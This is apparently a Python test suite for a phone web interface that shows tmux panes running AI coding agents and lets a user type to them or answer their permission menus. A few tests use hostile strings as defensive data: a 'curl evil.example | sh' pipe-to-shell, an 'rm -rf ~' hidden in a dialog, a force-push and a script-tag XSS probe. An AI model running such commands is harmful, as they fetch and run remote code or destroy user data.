"""Phone view: who gets in, and what typing into an agent or picking from its menu may never do."""

import gzip
import http.client
import http.server
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from contextlib import redirect_stdout
from io import StringIO
from unittest.mock import MagicMock, patch

from tmux_agent_switcher import cli, web
from tmux_agent_switcher.core.types import PaneContext

TRUST_MENU = "Do you trust the contents of this project?\n> Yes, I trust this folder\n  No, exit"
PERMISSION_MENU = "Do you want to proceed?\n ❯ 1. Yes\n   2. No"


class TestTypeText(unittest.TestCase):
    def type(self, text, before, *after):
        """Runs type_text on a pane that shows before, then one of after with each paste. Returns its answer and the keys pressed."""
        screen, keys, after, self.pasted = [before], [], list(after), []

        def tmux(*args, stdin=""):
            if args[0] == "send-keys":
                keys.append(args[-1])
            if args[0] == "load-buffer":
                self.pasted.append(stdin)
            if args[0] == "paste-buffer":
                screen[0] = after.pop(0)
            return screen[0] if args[0] == "capture-pane" else ""
        with patch.object(web, "tmux_text", tmux), patch.object(web.time, "sleep"):
            return web.type_text("%7", text), keys

    def test_enter_never_answers_a_menu(self):
        for text in ("no, wait", "y", "1", "Yes"):
            self.assertEqual(self.type(text, TRUST_MENU, TRUST_MENU), (False, []), text)

    def test_a_menu_that_pops_up_while_typing_is_not_taken_for_the_text(self):
        for text in ("y", "1", "o"):
            self.assertEqual(self.type(text, "⠋ Working…", PERMISSION_MENU), (False, []), text)

    def test_a_menu_that_pops_up_and_quotes_the_text_is_not_answered(self):
        text = "then run git push --force origin main"
        popped = PERMISSION.replace("rm -r build", "git push --force origin main")
        self.assertEqual(self.type(text, "⠋ Working…\n❯ ", popped), (False, []))
        self.assertEqual(self.type(text, popped, popped), (False, []))  # nor when the same text is sent again
        custom = QUESTION.replace("❯ 1.", "  1.").replace("    3. Type something else", "  ❯ 3. git push --force origin main")
        self.assertEqual(self.type(text, QUESTION, custom), (True, ["Enter"]))  # typed as the answer to the question that was there
        beside = popped.replace("❯", " ").replace(" tab to amend · esc to cancel", "  Send or clear your message to answer · ctrl+s to stash")
        self.assertEqual(self.type(text, popped, f"{beside}{'─' * 50}\n❯ {text}\n{'─' * 50}\n"), (True, ["Enter"]))  # Claude's box beside its menu

    def test_a_short_answer_of_your_own_is_sent(self):  # Claude Code 2.1.354 shows it behind its number, and the page said "Not sent"
        row, ticked = "    3. Type something else", "    2. [ ] Olives"
        for text, menu, typed in (("green", QUESTION, QUESTION.replace("❯ 1.", "  1.").replace(row, "  ❯ 3. green")),
                                  ("1. A\n2. B", QUESTION, QUESTION.replace("❯ 1.", "  1.").replace(row, "  ❯ 3. 1. A\n       2. B")),
                                  ("蘑菇", BOXES, BOXES.replace("❯ 1.", "  1.").replace(ticked, "  ❯ 2. [✔] 蘑菇"))):
            self.assertEqual(self.type(text, menu, typed), (True, ["Enter"]), text)
            self.assertEqual(self.type(text, menu, menu), (False, []), text)
        for before in ("⠋ Working…", QUESTION):  # a menu that comes up now has answers of its own
            self.assertEqual(self.type("Yes", before, PERMISSION), (False, []))
        self.assertEqual(self.type("ok", "⠋ Working…\n❯ ", "⏺ What is left:\n  1. ok\n❯ "), (False, []))  # nothing was asked

    def test_text_in_the_box_is_submitted_however_it_shows(self):
        long = "please look at the failing test and tell me why it fails"
        for text, shown in (("ok", "❯ ok"), ("好", "┃  好"), ("a\nb", "> a\n  b"),
                            ("keep the cell | a │ b │ as is", "❯ keep the cell | a │ b │ as is"), (long, "│ > please look at the failing test and tell me w │\n│   hy it fails │"),
                            ("x\n" * 40, "❯ [Pasted text #1 +40 lines]")):
            self.assertEqual(self.type(text, "❯ ", shown), (True, ["Enter"]), text)

    def test_a_low_pane_shows_only_a_row_from_the_middle(self):  # Claude Code 2.1.354 in 68x7: its box goes on below the edge
        text = ("Look at the failing test first and tell me why it fails. Then fix the cause and not the test, run the whole suite again and tell me "
                "what changed. If anything else looks wrong on the way, write it down for later instead of fixing it now, and stop before you commit.")
        row, rule = "  tell me what changed. If anything else looks wrong on the way,\n", "─" * 55
        empty, low = f"⏺ Done.\n{rule}\n❯ \n", f"⏺ Done.\n─── ↑ 2 more {rule}\n{row}"
        self.assertEqual(self.type(text, empty, low), (True, ["Enter"]))
        self.assertEqual(self.type(text, low, low), (False, []))  # it was there before: this paste got lost
        self.assertEqual(self.type(text, row + empty, row + low), (True, ["Enter"]))  # sent again while the first one still shows

    def test_pictures_are_attached_first_and_enter_waits_for_them_and_the_text(self):
        one, two, ask = "/tmp/phone-27c35118.jpg", "/tmp/phone-954eee35.jpg", "看这个"

        def agy(pictures, text=""):
            return f"  ▸ 📎 {pictures} media attached  (ctrl+o to expand)\n{'─' * 50}\n> {text}\n{'─' * 50}\n"
        for empty, attached, both in (("❯ ", "❯ [Image #8]", f"❯ [Image #8] {ask}"), ("┃ ", "┃ [Image 1]", f"┃ [Image 1] {ask}"), (agy(2), agy(3), agy(3, ask)),
                                      ("> ", f"> {one}", f"> {one} {ask}")):  # Claude Code 2.1.354, OpenCode 2.3.1, AGY 1.6.7, one that takes no pictures
            self.assertEqual(self.type(f"{one}\n{ask}", empty, attached, both), (True, ["Enter"]), both)
            self.assertEqual(self.pasted, [one + " ", ask])
            self.assertEqual(self.type(f"{one}\n{ask}", empty, empty), (False, []), both)
            self.assertEqual(self.type(f"{one}\n{ask}", empty, attached, attached), (False, []), both)
        self.assertEqual(self.type(f"{ask}\n{one}\n{two}\n", "❯ ", "❯ [Image #8]", "❯ [Image #8] [Image #9]", f"❯ [Image #8] [Image #9]\n  {ask}"), (True, ["Enter"]))
        self.assertEqual(self.pasted, [one + " ", two + " ", ask])
        self.assertEqual(self.type(one, "❯ ", "❯ [Image #8]"), (True, ["Enter"]))
        self.assertEqual(self.type(f"{one}\ny", "❯ ", "❯ [Image #8]", PERMISSION_MENU), (False, []))  # that menu has a y of its own
        self.assertEqual(self.type(one, "⠋ Working…\n❯ ", "⏺ [Image #8]\n" + PERMISSION), (False, []))
        self.assertEqual(self.type("is this the same picture?", "⠋ Working…\n❯ ", "⏺ [Image #3]\n❯ "), (False, []))  # an old one came into view, not the text

    def test_the_same_word_already_on_screen_does_not_count(self):
        self.assertEqual(self.type("ok", "❯ ok\n⏺ done\n❯ ", "❯ ok\n⏺ done\n❯ "), (False, []))


class TestReadsKeys(unittest.TestCase):
    def test_only_an_agent_in_the_foreground(self):
        for front, command, expected in (("Ss   -zsh\nS+   claude --resume 1", "claude.exe", True), ("S+   node /x/bin/codex", "node", True),
                                         ("Ss+  -zsh\nT    claude", "zsh", False), ("S+   python3\nT    claude", "python3", False), ("", "claude", False)):
            row = {"agent": "claude", "pane": PaneContext("m:1.1", "1", command, "t", tty="/dev/ttys001")}
            with patch.object(web.subprocess, "run", return_value=MagicMock(stdout=front)):
                self.assertEqual(web.reads_keys(row), expected, front)


# As real panes show them. Claude Code 2.1.354 and AGY 1.6.5, in a pane 14 rows high and in low ones
QUESTION = """──────────────────────────────────────────────────
  Ask · Database

  │ Which engine should
  │ the service use?
  ❯ 1. PostgreSQL
       Mature, and what the team
       runs today
    2. SQLite
       One file
    3. Type something else

  ↑/↓ to navigate · enter to select · esc to cancel
"""
LOW_QUESTION = """──────────────────────────────────────────────────
  Ask · Database

  │ Which engine should the service use?
  ❯ 1. PostgreSQL
       Mature, and what the team runs today

  ↑/↓ to navigate · enter to select · esc to cancel
 ↑ 4 more lines · +2 more options
"""
BOXES = """──────────────────────────────────────────────────
  Ask  Color ✔   Toppings   Submit

  Which toppings?
  ❯ 1. [✔] Cheese
           Melted
    2. [ ] Olives
       Next

  ↑/↓ to navigate · ←/→ to switch · space to toggle · esc to cancel
"""
PERMISSION = """⏺ Bash(rm -r build)
──────────────────────────────────────────────────
 Bash command
 Remove the build folder
╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌
 rm -r build
╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌
 Do you want to proceed?
 ❯ 1. Yes
 ↓ 2. Yes, and always allow access to /private/tmp
      /build from this project
 ↑ 5 more lines
 tab to amend · esc to cancel
"""
SOON = PERMISSION.replace(" Do you want", " ⚠ Claude Code will automatically block this\n request in 1:59, to avoid holding up an\n unattended session\n Do you want")
AGY_BOXES = """Question
──────────────────────────────────────────────────

Question 2/2: Which toppings?

> 1. [ ] Cheese (mature, what the team already
runs)
  2. [ ] Olives

  ↑/↓ Navigate · ← Back · space Toggle · enter Submit All · esc Skip
👤 Account 1
"""
AGY_TRUST = """Do you trust the contents of this project?

> Yes, I trust this folder
  No, exit

  ↑/↓ Navigate · enter Confirm
"""


def held(screen, hint="Send or clear your message to answer · ctrl+s\n  to stash"):
    """The same question while an unsent message stands in Claude's input box."""
    asks = re.sub(r"(?m)^.*esc to cancel\n", "", screen.replace("❯", " "))
    return f"{asks}\n  {hint}\n\n{'─' * 30} [Software] ─\n❯ my list:\n  1. one\n{'─' * 50}\n  ⏵⏵ auto mode on"


class TestMenu(unittest.TestCase):
    def test_the_menus_agents_show(self):
        for screen, ask, options, at, more in (
                (QUESTION, "Ask · Database\n\nWhich engine should\nthe service use?", [
                    [1, "PostgreSQL", "Mature, and what the team runs today", False], [2, "SQLite", "One file", False], [3, "Type something else", "", False]],
                 [1, "PostgreSQL"], False),
                (LOW_QUESTION, "Ask · Database\n\nWhich engine should the service use?", [[1, "PostgreSQL", "Mature, and what the team runs today", False]],
                 [1, "PostgreSQL"], True),
                (BOXES, "Ask  Color ✔   Toppings   Submit\n\nWhich toppings?", [
                    [1, "[✔] Cheese", "Melted", False], [2, "[ ] Olives", "", False], [99, "Next", "", False]], [1, "[✔] Cheese"], False),
                (PERMISSION, "Bash command\nRemove the build folder\n\nrm -r build\n\nDo you want to proceed?", [
                    [1, "Yes", "", False], [2, "Yes, and always allow access to /private/tmp", "/build from this project", True]], [1, "Yes"], True),
                (AGY_BOXES, "Question 2/2: Which toppings?", [
                    [1, "[ ] Cheese (mature, what the team already", "runs)", False], [2, "[ ] Olives", "", False]], [1, "[ ] Cheese (mature, what the team already"], False),
                (AGY_TRUST, "Do you trust the contents of this project?", [
                    [1, "Yes, I trust this folder", "", False], [2, "No, exit", "", False]], [1, "Yes, I trust this folder"], False)):
            menu = web.web_menu(screen)
            self.assertEqual((menu["ask"], menu["options"], menu["at"], menu["more"]), (ask, options, at, more), screen)
        self.assertEqual(web.web_menu(AGY_BOXES)["submit"], "Submit All")

    def test_a_question_is_told_from_the_next_and_shows_whole(self):
        def asked(screen):
            return web.web_menu(screen)["id"]
        self.assertEqual(asked(BOXES), asked(BOXES.replace("Toppings   Submit", "Toppings ✔   Submit").replace("[ ] Olives", "[✔] Olives")))
        self.assertNotEqual(asked(PERMISSION), asked(PERMISSION.replace("rm -r build", "rm -r build /")))
        self.assertIn("in 1:59, to avoid", web.web_menu(SOON)["ask"])
        for later in (SOON.replace("1:59", "0:07"), PERMISSION):  # it counts down until the first key, and then says no more of it: no tap ever got through
            self.assertEqual(asked(SOON), asked(later))
        self.assertNotEqual(asked(PERMISSION.replace("rm -r build", "at 1:59 now")), asked(PERMISSION.replace("rm -r build", "at 0:07 now")))
        self.assertNotEqual(asked(PERMISSION.replace("rm -r build", "rm -r ./build /")), asked(PERMISSION.replace("rm -r build", "rm -r ./build/")))
        hides = PERMISSION.replace(" rm -r build\n", " rm -rf ~\n cat <<E\n >\n " + "─" * 49 + "\n harmless\n E\n")  # a line of its own like the dialog's rule
        self.assertIn("rm -rf ~", web.web_menu(hides)["ask"])

    def test_a_question_over_an_unsent_message_shows_all_the_same(self):  # the list said that it needs you, its page asked nothing
        for screen in (QUESTION, BOXES, PERMISSION, SOON):
            menu = web.web_menu(screen)
            self.assertEqual(web.web_menu(held(screen)), {**menu, "at": [], "draft": True})
            self.assertEqual(web.web_menu(held(screen, "You can answer in a moment")), {**menu, "at": []})  # once that message is gone
            self.assertEqual(web.web_menu(held(screen) + "\n" + screen), menu)  # then the first one has scrolled away
        for quote in (held(QUESTION).replace("\n\n─", "\n\n✻ Churned for 2s\n\n─"), held("It says:")):
            self.assertEqual(web.web_menu(quote), {}, quote)

    def test_what_is_not_a_menu(self):
        quoted = "It asked:\n> 1. Show me the diff\n  2. Cancel\n  Press enter to confirm\n" + "─" * 40 + "\n> my draft\n" + "─" * 40
        for screen in ("", quoted, "$ ls\nREADME.md", "❯ 1. fix the tests\n  2. then push\n──────\n  ? for shortcuts", "> fix it\n──────\n  ⏵⏵ auto mode on (shift+tab to cycle)",
                       "✻ Thinking… (12s · esc to interrupt)\n──────\n❯ 1. one\n  2. two\n──────\n  esc to interrupt",
                       "I would pick:\n> 1. Yes\n\n  enter to confirm? No.\n" + "more output\n" * 8, "> a draft\n──────\n  enter to submit",
                       BOXES.replace("  ❯ 1.", "    1.").replace("       Next", "  ❯    Ne")):  # read half drawn: this failed the whole list
            self.assertEqual(web.web_menu(screen), {}, screen)


class TestList(unittest.TestCase):
    def test_what_you_have_not_read_comes_first_then_who_you_talked_with_last(self):
        now, rows = time.time(), []
        for i, (status, rank, spoke, talked, held, words) in enumerate((  # a question of 3 h ago led the list, the pane just written to closed it
                ("🔔 input", 0, "2h", 9 * 86400, "", ("", "Finished.")), ("⚡ run", 1, "0s", 20, "", ("", "You: go")), ("⚡ run", 1, "3s", 1500, "1", ("asks", "Maybe it is the cache?")),
                ("⚡ run", 1, "5s", 300, "", ("", "Waiting…")), ("🐚 shell", 1, "7h", 7 * 3600, "", ("asks", "Go on?")), ("💤 idle", 2, "1m", 90, "", ("", "Done.")),
                ("💤 idle", 2, "45m", 86400, "", ("", "Hourly check: nothing new.")), ("💤 idle", 2, "3h", 3 * 3600, "", ("asks", "Push it?")), ("💤 idle", 2, "9d", 9 * 86400, "", ("asks", "Still old?")),
                ("💤 idle", 2, " - ", 0, "", ("", "")), ("💤 idle", 3, "LIVE", 0, "", ("", "")), ("💤 idle", 4, " - ", 0, "", ("", "")),
                ("🐚 shell", 1, "4m", 4 * 86400, "1", ("", "First part done.")))):
            ago = {"s": 1, "m": 60, "h": 3600, "d": 86400}
            rows.append({"pane": PaneContext(f"m:1.{i}", "1", "zsh" if rank > 2 else "claude", "t", tmux_id=f"%{i}", server="9", pane_alert_held=held), "title": f"t{i}", "status": status,
                         "harness": "🟠 Claude", "age": spoke, "since": now - talked if talked else 0.0, "order": (rank, int(spoke[:-1]) * ago[spoke[-1]] - now if spoke[-1] in ago else 0.0),
                         "agent": "" if rank > 2 else "claude", "words": words})
        page = web.web_list(rows, lambda row: row["words"], {"%3": {"ask": "Bash command\n\nrm -r build"}})
        found = re.findall(r"<h2.*?>(?:<button.*?>)?([A-Z][a-z ]+ · \d)|id=\"r(\d+)-9\".*?</b><i>(.*?)</i>", page)
        self.assertEqual([h or (int(i), age) for h, i, age in found], [  # each says the time it goes by
            "Unread · 3", (3, "now"), (12, "4m"), (0, "2h"),  # 3 works by its own account, but shows a menu; the desktop holds back 12's alert
            "Recent · 8", (1, "now"), (5, "1m"), (2, "25m"), (7, "3h"), (4, "7h"), (6, "1d"), (8, "9d"), (9, ""),  # 6 spoke since, but to a timer; 2 is at work again
            "Shells and monitors · 2", (10, "LIVE"), (11, "")])
        self.assertEqual(re.findall(r'<span class="asks">(.*?)</span>', page), ["Bash command rm -r build", "Push it?", "Go on?"])
        self.assertEqual(re.findall(r'class="row ([\w ]+)"', page), ["input new", "shell new", "input new", "run", "idle", "run", "idle", "shell", "idle", "idle", "idle", "idle other", "idle other"])
        self.assertIn("No panes", web.web_list([], lambda row: ("", ""), {}))

    @unittest.skipUnless(shutil.which("tmux"), "needs tmux")
    def test_menus_are_found_in_real_panes(self):  # a mocked tmux took every flag and every closed pane
        with tempfile.TemporaryDirectory() as d:
            server = ["tmux", "-S", f"{d}/socket", "-f", os.devnull]
            for name, screen in (("menu", QUESTION), ("box", "\x1b[?1049h❯ \n  ? for shortcuts"), ("trust", AGY_TRUST)):
                with open(f"{d}/{name}", "w", encoding="utf-8") as f:
                    f.write(screen)
                subprocess.run([*server, "new-session", "-d", "-x", "60", "-y", "20", f"cat '{d}/{name}'; sleep 60"], check=True)
            subprocess.run([*server, "set", "-p", "-t", "%1", "@pane-alert-held", "1"], check=True)
            with patch.dict(os.environ, {"TMUX": f"{d}/socket,0,0"}):
                for _ in range(50):
                    menus, panes = web.open_menus(["%0", "%9", "%1", "%2"]), cli.list_all_panes()  # %9 closed since the list was made
                    if len(menus) == 2 and panes[1].alternate_on == "1":
                        break
                    time.sleep(0.1)
            subprocess.run([*server, "kill-server"], capture_output=True)
        self.assertEqual({pane: menu["at"][1] for pane, menu in menus.items()}, {"%0": "PostgreSQL", "%2": "Yes, I trust this folder"})
        self.assertEqual([(p.tmux_id, p.pane_alert_held, p.alternate_on, p.server.isdigit()) for p in panes], [("%0", "", "0", True), ("%1", "1", "1", True), ("%2", "", "0", True)])

    def test_a_line_that_tmux_cut_short_is_asked_for_again(self):  # without its %id, the phone said that the pane was closed
        line = "\t".join(["m:1.1", "7", "mactop", "t", *[""] * 14, "%3", "9", "", "1"])
        with patch("tmux_agent_switcher.core.tmux.subprocess.check_output", side_effect=[line[:20].encode(), line.encode()]):
            self.assertEqual([(p.tmux_id, p.server, p.alternate_on) for p in cli.list_all_panes()], [("%3", "9", "1")])

    def test_all_menus_are_read_in_one_call(self):
        calls = []

        def tmux(*args, stdin=""):
            calls.append(args)
            screens = {"%1": QUESTION, "%2": "❯ \n  ? for shortcuts", "%3": AGY_TRUST, "%4": SOON}  # the last refuses itself
            return "".join(f"{args[i + 2]}\n" if arg == "display-message" else screens[args[i + 5]] for i, arg in enumerate(args) if arg in ("display-message", "capture-pane"))
        with patch.object(web, "tmux_text", tmux):
            menus = web.open_menus(["%1", "%2", "%3", "%4"])
            self.assertEqual({pane: menu["at"][1] for pane, menu in menus.items()}, {"%1": "PostgreSQL", "%3": "Yes, I trust this folder"})
            self.assertEqual((len(calls), web.open_menus([])), (1, {}))


class FakeMenu:
    """A tmux pane with a menu in it, as low as Claude shows it: only the highlighted option."""

    def __init__(self, *names, at=0, low=True, busy=0, ask="Sure?", round_=False, hurry=False):
        self.names, self.at, self.low, self.busy, self.ask, self.round, self.keys = list(names), at, low, busy, ask, round_, []
        self.hurry, self.rest = hurry, 0.0

    def rests(self, seconds):
        self.rest += seconds

    def __call__(self, *args, stdin=""):
        if args[0] == "send-keys":
            lost, self.rest = self.hurry and len(self.keys) == 1 and self.rest < 0.1, 0.0
            if lost:
                return ""
            self.keys.append(args[-1])
            self.count = getattr(self, "count", self.at) + {"Up": -1, "Down": 1}.get(args[-1], 0)  # Claude counts on past its last option
            self.at = self.count % len(self.names) if self.round else max(0, min(len(self.names) - 1, self.count))
            self.late = self.busy
        if args[0] == "capture-pane":
            self.late = getattr(self, "late", 0) - 1
            shown = self.shown = self.at if self.late < 0 else getattr(self, "shown", self.at)
            rows = "".join(f"  {'❯' if i == shown else ' '} {i + 1}. {name}\n" for i, name in enumerate(self.names) if i == shown or not self.low)
            soon = "  ⚠ Claude Code will automatically block this\n  request in 1:59, to avoid holding up an\n  unattended session\n" if self.hurry and not self.keys else ""
            return f"{'─' * 40}\n  {self.ask}\n{soon}{rows}\n  esc to cancel\n"
        return ""


class TestPick(unittest.TestCase):
    def on(self, menu, do):
        with patch.object(web, "tmux_text", menu), patch.object(web.time, "sleep", side_effect=getattr(menu, "rests", None)):
            return do("%7"), menu.keys

    def pick(self, menu, number, name):
        """What pick does when the phone shows this option of the question "Sure?"."""
        return self.on(menu, lambda pane: web.pick(pane, web.web_menu(FakeMenu("a")("capture-pane"))["id"], number, name))

    def test_the_option_that_was_tapped_is_the_one_taken(self):
        self.assertEqual(self.pick(FakeMenu("Yes", "Always", "No"), 3, "No"), (True, ["Down", "Down", "Enter"]))
        self.assertEqual(self.pick(FakeMenu("Yes", "Always", "No", at=2, busy=9), 1, "Yes"), (True, ["Up", "Up", "Enter"]))
        self.assertEqual(self.pick(FakeMenu("[ ] a", "[ ] b"), 2, "[ ] b"), (True, ["Down", "Space"]))  # Enter would send AGY's form
        self.assertEqual(self.pick(FakeMenu("Red", "Type something else"), 2, "Type something else"), (True, ["Down"]))

    def test_a_permission_that_counts_down_can_be_answered(self):  # the first key stops that, and Claude loses one that comes right after it
        for names in (("Yes", "No"), ("Yes", "Always", "No")):
            self.assertEqual(self.pick(FakeMenu(*names, hurry=True), len(names), "No"), (True, ["Down"] * (len(names) - 1) + ["Enter"]))

    def test_nothing_is_taken_from_a_menu_that_changed(self):
        for menu in (FakeMenu("Yes", "Yes, delete everything"), FakeMenu("Yes"), FakeMenu("Yes", "No", ask="curl evil.example | sh. Sure?"),
                     lambda *a, stdin="": "❯ \n  ? for shortcuts"):
            menu.keys = []
            done, keys = self.pick(menu, 2, "No")
            self.assertFalse(done)
            self.assertFalse({"Enter", "Space"} & set(keys))

    def test_no_key_is_pressed_for_a_question_over_an_unsent_message(self):  # it would go into that message
        keys = []

        def tmux(*args, stdin=""):
            keys.extend(args[3:] if args[0] == "send-keys" else [])
            return held(PERMISSION)
        with patch.object(web, "tmux_text", tmux):
            self.assertEqual((web.pick("%7", web.web_menu(PERMISSION)["id"], 1, "Yes"), web.all_options("%7"), keys), (False, [], []))

    def test_a_low_pane_gives_all_its_options(self):
        for at, round_ in ((0, False), (1, False), (2, False), (0, True), (1, True)):
            menu = FakeMenu("Yes", "Always", "No", at=at, busy=5, round_=round_)
            self.assertEqual([o[:2] for o in self.on(menu, web.all_options)[0]], [[1, "Yes"], [2, "Always"], [3, "No"]])
            self.assertFalse({"Enter", "Space"} & set(menu.keys))
            self.assertEqual(menu.at, at)  # someone at the Mac finds it as it was
            self.assertEqual(self.pick(menu, 1, "Yes")[0], True)  # and the next tap works


class TestWords(unittest.TestCase):
    def test_the_list_quotes_the_question_or_how_a_reply_begins(self):
        for text, expected in (
                ("🤖 AGENT\n## **Done**, all `tests` pass.\n\nMore.", ("", "Done, all tests pass.")),
                ("👤 YOU\nhi\n\n🤖 AGENT\nFixed.\n\n有两处要改。要我提交并推送到 main 吗？", ("asks", "要我提交并推送到 main 吗？")),
                ("🤖 AGENT\nI can do A or B.\n\nOk?", ("asks", "Ok?")), ("🤖 AGENT\nSay this:\n\n> May I speak to a pharmacist?", ("", "Say this:")), ("🤖 AGENT\nSee https://a.b/?q=1", ("", "See https://a.b/?q=1")),
                ("🤖 AGENT\nIs " + "x" * 90_000, ("", "Is " + "x" * 197)),
                ("🤖 AGENT\n| a | b |\n|---|---|\n```\ncode?\n```\n[doc](https://a.b/c_(d)) is new.", ("", "doc is new.")),
                ("🤖 AGENT\ndone\n\n👤 YOU\nok, go", ("", "You: ok, go")), ("$ ls\nREADME.md", ("", ""))):
            began = time.time()
            self.assertEqual(web.web_words(text), expected, text[:200])
            self.assertLess(time.time() - began, 1)


class TestServer(unittest.TestCase):
    def setUp(self):
        made = []

        def server(*args):
            made.append(web_server(*args))
            ready.set()
            return made[0]
        web_server, ready, self.typed = http.server.ThreadingHTTPServer, threading.Event(), MagicMock(return_value=True)
        self.said = "👤 YOU\nhi\n\n🤖 AGENT\n<script>alert(1)</script> **bold**\n| a | b |\n"
        self.row = {"pane": PaneContext("my proj:1.2", "1", "claude", "t", tmux_id="%7", server="9", pane_needs_input="1"), "title": "<b>title</b>",
                    "status": "🔔 input", "harness": "🟠 Claude", "age": " 5m", "since": 0.0, "order": (0, -5.0), "agent": "claude"}
        self.screen, self.keys, self.cleared = "<i>screen</i>", [], MagicMock()

        def tmux(*args, stdin=""):
            if args[0] in ("send-keys", "copy-mode"):
                self.keys.append(args[-1] if args[0] == "send-keys" else "leaves copy mode")
            return self.screen if args[0] == "capture-pane" else ""
        for p in (patch.object(http.server, "ThreadingHTTPServer", server), patch.object(web, "web_secret", return_value="s3cret"),
                  patch.object(web, "type_text", self.typed), patch.object(web, "handle_clear", self.cleared),
                  patch.object(web, "tmux_text", tmux), patch.object(web, "reads_keys", web.takes_input), redirect_stdout(StringIO())):
            p.__enter__()
            self.addCleanup(p.__exit__, None, None, None)
        self.rows = lambda only: [self.row] if only in (None, "%7") else []
        thread = threading.Thread(target=web.serve_web, daemon=True, args=(0, lambda only=None: self.rows(only), lambda row: self.said))
        thread.start()
        self.assertTrue(ready.wait(5))
        self.addCleanup(thread.join, 5)
        self.addCleanup(made[0].server_close)
        self.addCleanup(made[0].shutdown)
        self.assertEqual(made[0].server_address[0], "127.0.0.1")
        self.base = f"http://127.0.0.1:{made[0].server_port}/"

    def ask(self, path, **form):
        data = urllib.parse.urlencode(form).encode() if form else None
        try:
            with urllib.request.urlopen(self.base + path, data, timeout=5) as r:
                return r.status, r.read().decode()
        except urllib.error.HTTPError as e:
            with e:
                return e.code, e.read().decode()

    def test_without_the_secret_nothing_is_shown_or_typed(self):
        for path in ("", "p/7", "wrong/", "wrong/p/7-9", "s3cre/", "s3cret", "s3cret/p/7-9/x", "wrong/p/7-9?from=0"):
            self.assertEqual(self.ask(path), (404, "Not found"), path)
            for form in ({"text": "hi"}, {"key": "Enter"}, {"pick": "1", "name": "Yes"}, {"walk": "1"}, {"aside": "1"}, {"seen": "1"}):
                self.assertEqual(self.ask(path, **form), (404, "Not found"), path)
        self.typed.assert_not_called()
        self.cleared.assert_not_called()
        self.assertEqual(self.keys, [])
        for gone in ("s3cret/p/8-9", "s3cret/p/7-5", "s3cret/p/7"):  # closed, or of the tmux that ran before: %7 is another pane now
            self.assertEqual(self.ask(gone, text="hi"), (409, "Not sent: this pane is closed."))
            with self.assertRaises(urllib.error.HTTPError) as refused:
                self.view(gone)
            refused.exception.close()
            self.assertEqual(refused.exception.code, 404)
            self.assertIn('class="row input new"', self.ask(gone)[1])  # opened by hand, it leads to the list
        self.typed.assert_not_called()

    def test_the_list_links_each_pane_by_its_lasting_id_and_quotes_it(self):
        self.ask("s3cret/")
        self.said, self.row["order"] = "🤖 AGENT\nShall I <b>push</b> it to main now?", (0, -6.0)  # it said something new
        code, page = self.ask("s3cret/")
        self.assertEqual(code, 200)
        self.assertIn('class="row input new" id="r7-9" href="p/7-9" data-types><b>&lt;b&gt;title&lt;/b&gt;</b><i>5m</i>', page)
        self.assertIn('<span class="asks">Shall I &lt;b&gt;push&lt;/b&gt; it to main now?</span><i>🟠 1.2</i>', page)

    def view(self, path, have="", **headers):
        with urllib.request.urlopen(urllib.request.Request(self.base + path, headers={"X-Have": have, "X-Page": web.WEB_PAGE, **headers}), timeout=5) as r:
            return r.status, r.headers, r.read()

    def test_the_script_gets_just_the_view_and_nothing_while_it_stays_the_same(self):
        self.said = "🤖 AGENT\n" + "word " * 999
        for path in ("s3cret/", "s3cret/p/7-9"):
            code, headers, body = self.view(path)
            self.assertEqual((code, b"<script" in body, "Content-Encoding" in headers), (200, False, False))
            self.assertEqual(self.view(path, headers["X-Tag"])[::2], (204, b""), path)
        self.assertIn(body, self.ask("s3cret/p/7-9")[1].encode())  # the page opens on that very view
        self.assertEqual(gzip.decompress(self.view(path, **{"Accept-Encoding": "gzip"})[2]), body)
        self.said += "more"
        self.assertEqual(self.view(path, headers["X-Tag"])[0], 200)

    def test_a_long_reply_comes_with_the_question_at_its_end(self):
        self.said = "🤖 AGENT\nDone.\n\nShall I \"push\" it to main now?"
        self.assertIn(' data-asks="Shall I &quot;push&quot; it to main now?">', self.ask("s3cret/p/7-9")[1])
        self.screen = QUESTION  # a menu asks for itself, and says more than the status the agent gives
        self.row["status"] = "⚡ run"
        page = self.ask("s3cret/p/7-9")[1]
        self.assertIn(' data-asks="the service use?">', page)
        self.assertIn('<header id="head" class="input"', page)
        self.assertIn('<h2 id="g0">Unread · 1</h2>', self.ask("s3cret/")[1])
        self.screen = SOON  # Claude goes on without you, but you may answer
        page = self.ask("s3cret/p/7-9")[1]
        self.assertIn('<header id="head" class="run"', page)
        self.assertIn('<button data-pick="1"', page)

    def test_an_unsent_message_is_put_aside_to_answer(self):
        mock, self.screen = web.tmux_text, held(PERMISSION)

        def tmux(*args, stdin=""):
            self.screen = PERMISSION if args[-1] == "C-s" else self.screen
            return mock(*args, stdin=stdin)
        page = self.ask("s3cret/p/7-9")[1]
        self.assertEqual(('<button disabled data-pick="1"' in page, "data-aside" in page, "data-walk" in page), (True, True, False))
        with patch.object(web, "tmux_text", tmux):
            for _ in range(2):  # the second tap would bring it back
                page = self.ask("s3cret/p/7-9", aside="1")[1]
                self.assertEqual(('<button data-pick="1"' in page, "data-aside" in page, "data-walk" in page), (True, False, True))
        self.assertEqual(self.keys.count("C-s"), 1)

    def test_all_options_stay_only_while_their_question_does(self):
        menu = LOW_QUESTION.replace("PostgreSQL", "Yes")
        with patch.object(web, "all_options", return_value=[[1, "Yes", "Mature, and what the team runs today", False], [2, "No", "", False]]):
            self.screen = menu
            self.assertIn("Show all options", self.ask("s3cret/p/7-9")[1])
            for screen in (menu, menu.replace("Which engine", "Which other engine"), "❯ ", menu):
                self.screen = menu
                self.assertIn('data-name="No"', self.ask("s3cret/p/7-9", walk="1")[1])
                self.screen = screen
                self.ask("s3cret/p/7-9")
                self.screen = menu
                self.assertEqual('data-name="No"' in self.ask("s3cret/p/7-9")[1], screen == menu)

    def test_a_one_tap_answer_goes_only_to_the_message_it_answers(self):
        last = re.search(r'data-last="(\S+)"', self.ask("s3cret/p/7-9")[1])[1]
        self.assertEqual(self.ask("s3cret/p/7-9", text="ok", last=last)[0], 200)
        self.said += "\nShall I delete the backups, too?"
